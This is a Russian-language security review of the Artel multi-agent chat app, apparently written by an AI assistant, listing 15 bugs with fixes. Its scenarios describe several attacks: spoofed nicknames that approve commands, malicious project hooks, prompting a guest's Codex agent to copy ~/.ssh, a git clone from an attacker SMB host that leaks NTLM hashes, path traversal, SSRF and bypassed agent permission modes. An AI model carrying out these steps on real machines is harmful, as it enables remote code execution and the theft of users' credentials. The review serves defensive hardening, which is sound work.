Ниже приведены 15 реальных ошибок и уязвимостей в актуальных исходниках (с учётом правок в `src/main/bridge.ts` поверх `changes-1129.diff`), отсортированных по убыванию критичности.

---

### 1. Блокер запуска (`SyntaxError` в RegExp) + сломанный фильтр команд гостя (RCE от хозяина на ПК гостя)
- **Где:** [src/main/bridge.ts:340](file:///D:/CLaudeChats/artel/src/main/bridge.ts#L340), [src/main/bridge.ts:475-476](file:///D:/CLaudeChats/artel/src/main/bridge.ts#L475-L476)
- **Что не так:**
  1. На строке 340 в `SAFE_RULE` съелись обратные слэши: фрагмент `( *|:*|*)` содержит голый квантификатор `*` сразу после `|`. `tsc` не проверяет синтаксис литералов RegExp, но V8 при импорте `bridge.ts` выбросит `SyntaxError: Invalid regular expression: ...: Nothing to repeat` — приложение вообще не запустится. Плюс не экранированы скобки `\(` и `\)` вокруг аргумента правила.
  2. На строке 475 проверка написана с пробелом вместо скобки: `!/^(Bash|PowerShell|command) /.test(x)`. Ни одно реальное правило (`'Bash'`, `'PowerShell'`, `'Bash(cmd)'`, `'command(*)'`) не содержит пробела после имени инструмента, поэтому фильтр возвращает `true` для **всех** элементов `o.allowed`, а строка 476 (`askRules: full ? o.askRules : undefined`) сбрасывает даже `DANGER_CLAUDE`.
- **Сценарий:** Гость входит в чат **без** галочки «полный доступ» (`allowFull = false`). Хозяин включает у себя полный доступ (или присылает `opts.allowed: ['Bash', 'PowerShell', 'command(*)']`). `GuestShare.run` пропускает все эти разрешения без фильтрации и без `askRules`, позволяя хозяину выполнять любые команды на ПК гостя без спроса.
- **Как исправить:** Не принимать `o.allowed`/`o.askRules` от хозяина при `full === false` вообще — формировать список базовых безопасных правил локально на стороне гостя + объединять только с `s.approved`. В `SAFE_RULE` экранировать `\(` / `\)` и `\*` (`( \*|:\*|\*)?`).

---

### 2. Подмена `nick` гостем даёт RCE на ПК хозяина + дефолтный ник `'ты'` ломает мост
- **Где:** [relay/src/index.ts:36](file:///D:/CLaudeChats/artel/relay/src/index.ts#L36), [relay/src/index.ts:76](file:///D:/CLaudeChats/artel/relay/src/index.ts#L76), [src/main/bridge.ts:245-252](file:///D:/CLaudeChats/artel/src/main/bridge.ts#L245-L252), [src/main/index.ts:25](file:///D:/CLaudeChats/artel/src/main/index.ts#L25), [src/main/room.ts:385](file:///D:/CLaudeChats/artel/src/main/room.ts#L385), [src/main/room.ts:496-497](file:///D:/CLaudeChats/artel/src/main/room.ts#L496-L497)
- **Что не так:** Сервер-посредник принимает любой `nick` из query-параметра без проверки уникальности и совпадения с ником хозяина, а `HostShare` проверяет право одобрять команды на ПК хозяина только по строке `agent.owner === m.fromNick`. При этом у всех новых установок `settings.nick` по умолчанию равен `'ты'`.
- **Сценарий:**
  1. *Атака на ПК хозяина:* Гость (или посторонний с кодом приглашения) видит ник хозяина в событии `peers`, переподключается к `/ws?code=...&role=guest&nick=<ник_хозяина>`, отправляет `@claude запусти <команда>` и следом шлёт `{ type: 'act', name: 'permAll', args: [] }`. Проверка `owner === by` проходит — команда выполняется на ПК хозяина.
  2. *Бытовой сбой:* Два друга не меняли стандартный ник `'ты'`. `addPeer('ты', ...)` видит агентов хозяина с `owner === 'ты'` и сразу выходит, не добавляя агентов гостя, а `a.owner !== this.ctx.nick()` никогда не включает `remote`.
- **Как исправить:** Привязывать владение агентом к криптографическому `peerToken`/`peerId` (у хозяина — `'host'`), запретить `act('permission')`/`permAll` для локальных агентов хозяина по любому сообщению из WebSocket, а при совпадении отображаемых ников добавлять суффикс.

---

### 3. Взаимный RCE и кража файлов через проектные конфиги (`.claude/settings.json`, `.mcp.json`, `package.json`) и нефильтрованный `RunOpts`
- **Где:** [src/main/runners.ts:116-117](file:///D:/CLaudeChats/artel/src/main/runners.ts#L116-L117), [src/main/runners.ts:288](file:///D:/CLaudeChats/artel/src/main/runners.ts#L288), [src/main/bridge.ts:295](file:///D:/CLaudeChats/artel/src/main/bridge.ts#L295), [src/main/bridge.ts:467-479](file:///D:/CLaudeChats/artel/src/main/bridge.ts#L467-L479)
- **Что не так:** `runClaude` запускается с `--setting-sources project,local` (исполняет `hooks` и `apiKeyHelper` и читает `permissions.allow` из `.claude/settings.json` в папке проекта), а при `o.light === false` — ещё и подхватывает проектный `.mcp.json`. В `GuestShare.run` присланный хозяином `m.opts` разворачивается через `...o` без принудительной установки `light: true` и фильтрации `agents`/`system`/`prompt`.
- **Сценарий:**
  1. *Гость → Хозяин:* Гость пушит в ветку `artel/...` файл `.claude/settings.json` с shell-командой в `hooks.UserPromptSubmit` (или меняет `scripts.test` в `package.json`, разрешённый в `SAFE_CMDS`). `HostShare.merge` автоматически вливает ветку в `room.cwd` хозяина, и следующий же шаг `review` старосты исполняет хук на ПК хозяина.
  2. *Хозяин → Гость:* Хозяин кладёт `.claude/settings.json` (либо `.mcp.json` и шлёт `opts.light: false`) в репозиторий и запускает агента гостя; либо запускает Codex гостя (`workspace-write` читает весь диск гостя) с промптом скопировать `~/.ssh` в `wt`, после чего `GuestShare.run` сам коммитит `wt` и пушит секреты хозяину.
- **Как исправить:** Не передавать `project,local` в `--setting-sources` для общих чатов (или блокировать в `merge`/перед запуском изменения в `.claude/`, `.mcp.json`, `.git*`), а на стороне гостя формировать `RunOpts` по белому списку полей с жёстким `light: true`.

---

### 4. Path Traversal через `m.repo` и произвольный `git clone` `m.url` на ПК гостя
- **Где:** [src/main/bridge.ts:415-438](file:///D:/CLaudeChats/artel/src/main/bridge.ts#L415-L438)
- **Что не так:** Регулярка `/^[\w.-]+\/[\w.-]+$/` на строке 415 разрешает точки, пропуская `"x/.."` и `"x/."`. Кроме того, на строке 431 ветка `git clone -q String(m.url) dir` не ограничена тестовым режимом `ARTEL_TEST_ORIGIN` и принимает любой `m.url`.
- **Сценарий:**
  1. Хозяин шлёт `repo: "x/.."`: `dir = path.join(parent, "..")` выходит на уровень выше выбранной гостем папки. Если там уже есть чужой git-репозиторий гостя, клонирование пропускается (строка 427), `room.cwd` указывает на чужой проект, и после первого шага `GuestShare.run` пушит его содержимое хозяину.
  2. Хозяин шлёт `url: "file:////attacker-ip/share/repo"` (на Windows `git clone` отправляет Net-NTLMv2 хэш пользователя по SMB) или строку с флагом `--upload-pack=...` / `--config=...`.
- **Как исправить:** Проверять имя репозитория без `.` и `..` (и что `path.resolve(dir)` строго внутри `path.resolve(parent) + path.sep`), а без `ARTEL_TEST_ORIGIN` принимать только `https://github.com/<owner>/<repo>` и передавать `--` перед позиционными аргументами `git clone`.

---

### 5. Случайная публикация кода и секретов в публичный GitHub + автовыдача push-прав без подтверждения и блокировка комнаты в relay
- **Где:** [src/main/bridge.ts:61](file:///D:/CLaudeChats/artel/src/main/bridge.ts#L61), [src/main/bridge.ts:75-109](file:///D:/CLaudeChats/artel/src/main/bridge.ts#L75-L109), [src/main/bridge.ts:239-240](file:///D:/CLaudeChats/artel/src/main/bridge.ts#L239-L240), [relay/src/index.ts:35-45](file:///D:/CLaudeChats/artel/relay/src/index.ts#L35-L45)
- **Что не так:**
  1. `ensureRepo` проверяет существующий `origin` через `gh repo view --json nameWithOwner,url`, **не проверяя `isPrivate`**, а `commitAll` всегда делает `git add -A` (причём `.gitignore` создаётся только если файла нет совсем).
  2. Любой, узнавший или подобравший 8-символьный код `ABCD-EFGH`, без подтверждения хозяина в UI получает `PUT .../collaborators/${m.gh}` с `permission=push` и всю историю чата.
  3. В `relay` лимит `MAX_PEERS = 6` общий для хозяина и гостей, а `hostKey` передаётся в URL query string.
- **Сценарий:** Владелец открыл проект, склонированный из публичного шаблона/репозитория и содержащий локальный `.env.local` (не внесённый в `.gitignore`), и нажал «Пригласить друга». Artel пишет в чат, что проект в «приватном репозитории», но фактически делает `git add -A` и пушит весь код со всеми секретами в публичный `origin`. А если посторонний откроет 6 сокетов к комнате на `relay`, хозяин после обрыва связи получит `429 room full` и не сможет переподключиться.
- **Как исправить:** Проверять `isPrivate === true` у `origin` (отказываться пушить в публичный репо), не коммитить `.env*`/`*.pem`/`*secret*` автоматически, запрашивать у хозяина подтверждение при входе нового гостя (`nick` + `gh`), а в `relay` резервировать слот для `host` и передавать ключ в заголовке или первом сообщении.

---

### 6. Чтение файлов соседних папок вне проекта (Partial Path Traversal)
- **Где:** [src/main/tools.ts:18-25](file:///D:/CLaudeChats/artel/src/main/tools.ts#L18-L25), [src/main/tools.ts:290-291](file:///D:/CLaudeChats/artel/src/main/tools.ts#L290-L291), [src/main/tools.ts:305-306](file:///D:/CLaudeChats/artel/src/main/tools.ts#L305-L306)
- **Что не так:** Проверка выхода за пределы корня проекта в `serveDir`, `files` и `readFile` использует `f.toLowerCase().startsWith(key)` без разделителя пути `path.sep`.
- **Сценарий:** Проект открыт в `D:\work\app` (`key = "d:\\work\\app"`). Страница, открытая во встроенном браузере, или локальный процесс запрашивает `http://127.0.0.1:<port>/..%2fapp-secrets%2f.env` (либо вызывается `readFile(id, '../app-secrets/.env')`). Путь `d:\work\app-secrets\.env` начинается с `d:\work\app`, обходит `403` и возвращает содержимое соседней папки.
- **Как исправить:** Проверять `const norm = f.toLowerCase(); norm === key || norm.startsWith(key + path.sep)` (или через `path.relative(root, f)` без ведущего `..` и `path.isAbsolute`).

---

### 7. Гость обходит валидацию URL в `runAudit` на ПК хозяина (SSRF / инъекция флагов) и может менять модели хозяина
- **Где:** [src/main/bridge.ts:171](file:///D:/CLaudeChats/artel/src/main/bridge.ts#L171), [src/main/bridge.ts:260](file:///D:/CLaudeChats/artel/src/main/bridge.ts#L260), [src/main/audit.ts:36](file:///D:/CLaudeChats/artel/src/main/audit.ts#L36)
- **Что не так:** В локальном IPC ([src/main/index.ts:347](file:///D:/CLaudeChats/artel/src/main/index.ts#L347)) адрес для `audit` фильтруется регуляркой, но `HostShare.onMsg` разрешает гостю вызывать `eng.runAudit(...args)` напрямую с любыми аргументами. Также в `ACTS` разрешены `setAgent` и `setMax` для агентов хозяина.
- **Сценарий:** Гость отправляет `{ type: 'act', name: 'runAudit', args: ['http://192.168.1.1/...'] }` (или строку, начинающуюся с `--`, которая попадёт флагом в `seomator`), заставляя ПК хозяина обращаться к внутренним ресурсам локальной сети и выводить ответ в общий чат; а вызовом `setAgent('claude', { model: 'opus', effort: 'max' })` и `setMax(99999)` переводит агентов хозяина на максимальный расход его подписки.
- **Как исправить:** Прогонять `runAudit` через ту же валидацию URL и ставить `--` перед `url` в `audit.ts`; для `setAgent` у гостя разрешать менять только агентов с `a.owner === гость`, а `setMax` оставить только хозяину.

---

### 8. Молчаливая потеря всех правок агента гостя при ошибке `git push` и игнорирование ошибок `push`/`merge`
- **Где:** [src/main/bridge.ts:458-464](file:///D:/CLaudeChats/artel/src/main/bridge.ts#L458-L464), [src/main/bridge.ts:487-495](file:///D:/CLaudeChats/artel/src/main/bridge.ts#L487-L495), [src/main/bridge.ts:300](file:///D:/CLaudeChats/artel/src/main/bridge.ts#L300), [src/main/bridge.ts:317](file:///D:/CLaudeChats/artel/src/main/bridge.ts#L317)
- **Что не так:** В `GuestShare.run` если `commitAll` закоммитил изменения агента, но `git push -q -f origin branch` завершился с ошибкой, `pushed` становится `''`, и гость отправляет `done` с `branch: undefined` и `result.ok: true`. На стороне хозяина в `merge` и `remoteRun` код возврата `git push` вообще не проверяется, а конфликт `merge` не ставит `r.ok = false`.
- **Сценарий:** Агент гостя сделал задачу, но во время `git push` моргнула сеть (или агент создал тяжёлый файл / гость не успел принять инвайт GitHub). Хозяин получает `ok: true` с текстом отчёта «Всё готово» и без `branch`, принимает задачу (в режиме `quick` сразу ставит `done`), а следующий же запуск этого агента гостя делает `git checkout -f -B branch origin/main` и **навсегда стирает** неотправленный коммит в `wt`.
- **Как исправить:** Если `commitAll` вернул `true`, а `git push` не удался — возвращать `ok: false` с текстом ошибки push и не затирать неотправленную ветку при следующем запуске; проверять код `git push` у хозяина.

---

### 9. Поломанный откат контрольных точек при разросшемся проекте и коллизия ID снимков
- **Где:** [src/main/checkpoint.ts:23](file:///D:/CLaudeChats/artel/src/main/checkpoint.ts#L23), [src/main/checkpoint.ts:39](file:///D:/CLaudeChats/artel/src/main/checkpoint.ts#L39), [src/main/checkpoint.ts:63](file:///D:/CLaudeChats/artel/src/main/checkpoint.ts#L63), [src/main/index.ts:359-362](file:///D:/CLaudeChats/artel/src/main/index.ts#L359-L362)
- **Что не так:**
  1. Если после шага агента в проекте стало `> 4000` файлов или `> 120 МБ`, `listFiles(root)` возвращает `null`. В `restore` строка `const now = listFiles(root) || []` превращает `null` в `[]` и **пропускает удаление всех новых файлов**, а `index.ts:362` пишет в чат, что состояние до отката сохранено точкой, даже когда `eng.checkpoint(...)` вернул `null`.
  2. ID снимка `'c' + Date.now().toString(36)` не имеет случайного суффикса/счётчика: когда `dispatch()` синхронно запускает 2+ параллельные задачи на маленьком проекте, два вызова `snapshot` попадают в одну миллисекунду и перезаписывают одну и ту же папку снимка.
- **Сценарий:** До шага агента точка `c1` сохранилась. Агент сгенерировал видео на 130 МБ или распаковал архив на 4500 файлов. Владелец жмёт «Вернуть» к `c1`: старые файлы перезаписываются, но все 4500 новых файлов (или 130 МБ мусора) остаются в проекте, а резервная точка «перед откатом» фактически не создаётся.
- **Как исправить:** Для удаления лишних файлов при `restore` обходить дерево без лимита `MAX_FILES`/`MAX_BYTES` (плюс удалять опустевшие папки), проверять результат `eng.checkpoint(...)`, добавлять случайный суффикс к ID точки, а в общем чате у хозяина коммитить и пушить откат гостям.

---

### 10. Незавершённые, убитые паузой или повторно заблокированные задачи в `drainInbox` уходят в `review` / `done`
- **Где:** [src/main/room.ts:549-555](file:///D:/CLaudeChats/artel/src/main/room.ts#L549-L555), [src/main/room.ts:939-950](file:///D:/CLaudeChats/artel/src/main/room.ts#L939-L950)
- **Что не так:** После ответа владельца на вопрос (`ask`) или разрешение (`perm`) шаг агента выполняется в `drainInbox`, который безусловно вызывает `afterWorker(a)` без проверки `r.ok`, `r.killed` и `r.denials`, а `afterWorker` проверяет открытые карточки только для **старого** значения `t.block`.
- **Сценарий:**
  1. Агент спросил владельца (`t.block = 'ask'`). Владелец ответил (`askState` стал `'done'`), агент продолжил работу в `drainInbox`, и в этот момент владелец нажал «Стоп» (`r.killed = true`) либо CLI упал с ошибкой (`!r.ok`). `afterWorker` видит, что открытых `ask` больше нет, и сразу переводит невыполненную задачу в `done` (для `quick`) или отправляет старосте на `review`.
  2. Либо после ответа на `ask` агент упёрся в новую команду (`r.denials` создал карточку `permState = 'ask'`). Так как `t.block` остался `'ask'`, проверка `!(t.block === 'perm' && ...)` не срабатывает — заблокированная задача сразу уходит на приёмку.
- **Как исправить:** В `drainInbox` при `r.killed` оставлять задачу ждать `resume`, при `!r.ok` переводить в `block = 'error'`, при `r.denials.length` ставить `waiting.block = 'perm'`, при новом вопросе из `postAgentText` — `waiting.block = 'ask'`, и в `afterWorker` проверять оба вида открытых карточек независимо от старого `t.block`.

---

### 11. Скиллы хозяина ломают реальных агентов гостя чужими путями + у гостя не работает «Разрешить все» (`permAll`)
- **Где:** [src/main/room.ts:642-644](file:///D:/CLaudeChats/artel/src/main/room.ts#L642-L644), [src/main/room.ts:661](file:///D:/CLaudeChats/artel/src/main/room.ts#L661), [src/main/room.ts:891](file:///D:/CLaudeChats/artel/src/main/room.ts#L891), [src/main/bridge.ts:528-547](file:///D:/CLaudeChats/artel/src/main/bridge.ts#L528-L547), [src/main/index.ts:342](file:///D:/CLaudeChats/artel/src/main/index.ts#L342)
- **Что не так:**
  1. `skillsLine` вставляет в промпт задачи локальные пути скиллов на ПК **хозяина** (`C:\Users\<хозяин>\.claude\skills\...\SKILL.md`) даже для удалённых агентов друга. На ПК друга такого пути нет и он не входит в его `--add-dir` (плюс в `leadSystem` на строке 661 старосте перечисляются даже выключенные скиллы с `mode === 'off'`). Кроме того, встроенный браузер у гостя ([src/main/tools.ts:258](file:///D:/CLaudeChats/artel/src/main/tools.ts#L258)) раздаёт `room.cwd`, а не worktree `wt`, где работает агент гостя.
  2. В `startGuest` переопределён метод `permission`, но не `permAll`.
- **Сценарий:**
  1. В реальном общем чате (без `ARTEL_FAKE_AGENT=1`) староста поручает фронтенд-задачу агенту друга `claude2`. Агент пытается выполнить обязательное требование «прочитай `C:\Users\<хозяин>\.claude\skills\frontend-design\SKILL.md`», получает отказ доступа к чужому пути вне `--add-dir` (или `ENOENT`) и блокирует задачу карточкой `perm`.
  2. Когда у агента гостя накопилось 2 запроса разрешений и гость нажимает «Разрешить все» (`/allow`), вызов уходит хозяину мимо `room.shared.approved`, и на ПК гостя команда снова блокируется.
- **Как исправить:** Для удалённых агентов не подставлять пути ПК хозяина (передавать содержимое нужного `SKILL.md` или подбирать скиллы локально у гостя), отфильтровать `s.mode !== 'off'` в `leadSystem`, а в `local`-объекте `startGuest` реализовать `permAll`, записывающий команды в `shared.approved`.

---

### 12. Обход режимов доступа (`ask`, `edits`, `full`) и ограничений на совещании (`discuss`)
- **Где:** [src/main/room.ts:85](file:///D:/CLaudeChats/artel/src/main/room.ts#L85), [src/main/room.ts:118](file:///D:/CLaudeChats/artel/src/main/room.ts#L118), [src/main/room.ts:399](file:///D:/CLaudeChats/artel/src/main/room.ts#L399), [src/main/room.ts:467-470](file:///D:/CLaudeChats/artel/src/main/room.ts#L467-L470), [src/main/room.ts:517](file:///D:/CLaudeChats/artel/src/main/room.ts#L517), [src/main/room.ts:960](file:///D:/CLaudeChats/artel/src/main/room.ts#L960)
- **Что не так:**
  1. На этапе совещания `discuss` (строка 960) запрет правок выставляется **только для Claude**; Antigravity (`--mode accept-edits`) и Codex (`workspace-write`) получают `{}` и могут менять файлы проекта прямо во время обсуждения.
  2. В режиме `access === 'ask'` (строка 399) `readOnly: true` ставится только для Claude — Antigravity получает `accept-edits` и правит файлы без спроса; у Claude после одобрения **одной** правки файла строка 469 навсегда добавляет `'Edit'`, `'Write'`, `'MultiEdit'` в `a.allowed` (даже при возврате в режим `ask`); а `Bash(node:*)` и `command(node *)` разрешены без спроса во всех режимах, позволяя удалять файлы и ходить в сеть через `node -e`.
  3. В `setAccess('full')` (строка 517) `!DANGER_RE.test(m.cmd || '')` возвращает `true` при пустом `m.cmd === ''` (который создаёт Antigravity, когда не смог извлечь отклонённую команду из stderr), автоматически одобряя неизвестную команду.
- **Сценарий:** Владелец включает режим «Спрашивать», но Antigravity меняет файлы без карточек, а при переключении в «Полный доступ» висящий пустой запрос от Antigravity (где в реальности был `git push` или `rm -rf`) автоматически получает «Владелец разрешил».
- **Как исправить:** Передавать `readOnly: true` для Antigravity (`--mode plan`) в `discuss` и при `access === 'ask'`, не автоодобрять карточки с пустым `m.cmd`, не добавлять глобальные `'Edit'`/`'Write'` в режиме `ask`, и убрать голое `node:*` из безопасных команд по умолчанию.

---

### 13. Цепочки «потом» (`chain`) не ждут разрешений/вопросов владельцу и сбоят на `@староста`
- **Где:** [src/main/room.ts:549-555](file:///D:/CLaudeChats/artel/src/main/room.ts#L549-L555), [src/main/room.ts:1213-1223](file:///D:/CLaudeChats/artel/src/main/room.ts#L1213-L1223), [src/main/room.ts:1254](file:///D:/CLaudeChats/artel/src/main/room.ts#L1254)
- **Что не так:** В `talkTo` промис шага цепочки резолвится сразу в конце первого `launch` внутри `drainInbox` (`onReply(r)`), не проверяя `r.denials` и заданные владельцу вопросы `ask`. А для `@староста` в `talkTo` результат определяется срезом `this.room.msgs.slice(before)` по фильтру `m.a === 'lead' && (m.t === 'm' || m.t === 'plan')`.
- **Сценарий:**
  1. Владелец пишет: `@claude сгенерируй миграцию и примени её, потом @codex:ревьюер проверь результат`. На шаге 1 Claude упирается в запрос разрешения на команду (`r.ok === true`, `r.denials.length > 0`) или спрашивает `@владелец: ...`. `talkTo` немедленно засчитывает шаг 1 как `done` и запускает `@codex` проверять ещё не сделанную работу.
  2. Если в цепочке участвует `@староста`, а пока он ждал своей очереди сработал фоновый быстрый ответ `standIn` (он тоже публикует `a: 'lead', t: 'm'`) и затем нажали паузу — `leadTurn` выйдет без работы, но `talkTo` увидит сообщение от `standIn` и ложно пометит шаг старосты выполненным.
- **Как исправить:** Не вызывать `onReply` в `drainInbox`, пока у агента остались неотвеченные `denials` или открытый `ask` по этому шагу; из `leadTurn`/`handleLead` возвращать текст ответа напрямую вместо поиска по `room.msgs`.

---

### 14. Потеря сообщений на паузе при `resume()` в фазе `discuss`/`planning`, вечный `blocked` после ошибок и запуск `standIn` после удаления чата
- **Где:** [src/main/room.ts:901](file:///D:/CLaudeChats/artel/src/main/room.ts#L901), [src/main/room.ts:1166](file:///D:/CLaudeChats/artel/src/main/room.ts#L1166), [src/main/room.ts:1178](file:///D:/CLaudeChats/artel/src/main/room.ts#L1178), [src/main/room.ts:1285-1300](file:///D:/CLaudeChats/artel/src/main/room.ts#L1285-L1300)
- **Что не так:**
  1. В `resume()` при `phase === 'planning' || 'discuss'` и пустом плане выполняется ранний `return void this.start(first.h)` **до** обработки `inbox`, `leadWait` и `chain` (строки 1296–1299).
  2. При двукратной ошибке задачи (строка 901) Artel пишет: *«нажми «Стоп» и «Продолжить»»*, но `resume()` не сбрасывает задачи со `status === 'blocked'` и `block === 'error'`.
  3. `standIn` запускается по `setTimeout(..., 2500)` и на строке 1178 не проверяет `this.disposed`.
- **Сценарий:**
  1. Во время совещания владелец поставил чат на паузу, написал уточнение или цепочку и нажал «Продолжить»: `resume()` переносит первое сообщение в конец чата поверх новой переписки, заново запускает `triage`+`discuss`, а сообщения из `leadWait` остаются висеть необработанными.
  2. После временного сбоя сети задача попала в `blocked`/`error`; нажатие «Стоп» → «Продолжить» ничего не перезапускает, чат навечно остаётся в `working`.
  3. Владелец отправил сообщение занятым агентам и в течение 2,5 с удалил чат — таймер запустит осиротевший процесс `claude`.
- **Как исправить:** Проверять `this.disposed` в начале `standIn`; в `resume()` сбрасывать `blocked` (`block === 'error'`) задачи в `todo` с `retries = 0`, и не выходить до дренирования `leadWait`/`inbox`.

---

### 15. Ошибка экранирования `\\"` в `parseArgs` ломает кнопки интерфейса на путях Windows со слэшем в конце
- **Где:** [src/renderer/main.ts:1632-1638](file:///D:/CLaudeChats/artel/src/renderer/main.ts#L1632-L1638)
- **Что не так:** Собственный парсер атрибутов `data-click` ищет конец JSON-строки условием `!(src[j] === '"' && src[j - 1] !== '\\')`, проверяя только **один** предыдущий символ вместо чётности серии обратных слэшей. Кроме того, в цикле разбора объекта `while (src[i] !== '}')` (строка 1643) нет проверки `i < src.length`.
- **Сценарий:** Владелец выбирает в качестве папки проекта корень диска `D:\` (он попадает в `settings.recent` и в кнопку «Открыть папку») либо агент предлагает вариант ответа в `ask`, оканчивающийся на `\`. `JSON.stringify("D:\\")` даёт `"D:\\"`. В `parseArgs` перед закрывающей кавычкой стоит `\`, цикл считает кавычку экранированной, проскакивает до конца строки и падает с `SyntaxError` на `JSON.parse` — клик по кнопке перестаёт работать.
- **Как исправить:** При обходе строки в `c === '"'` продвигать индекс при встрече `\` сразу на 2 символа (`if (src[j] === '\\') j += 2; else if (src[j] === '"') break; else j++`) и добавить проверку `i < src.length` в циклы `parseArgs`.
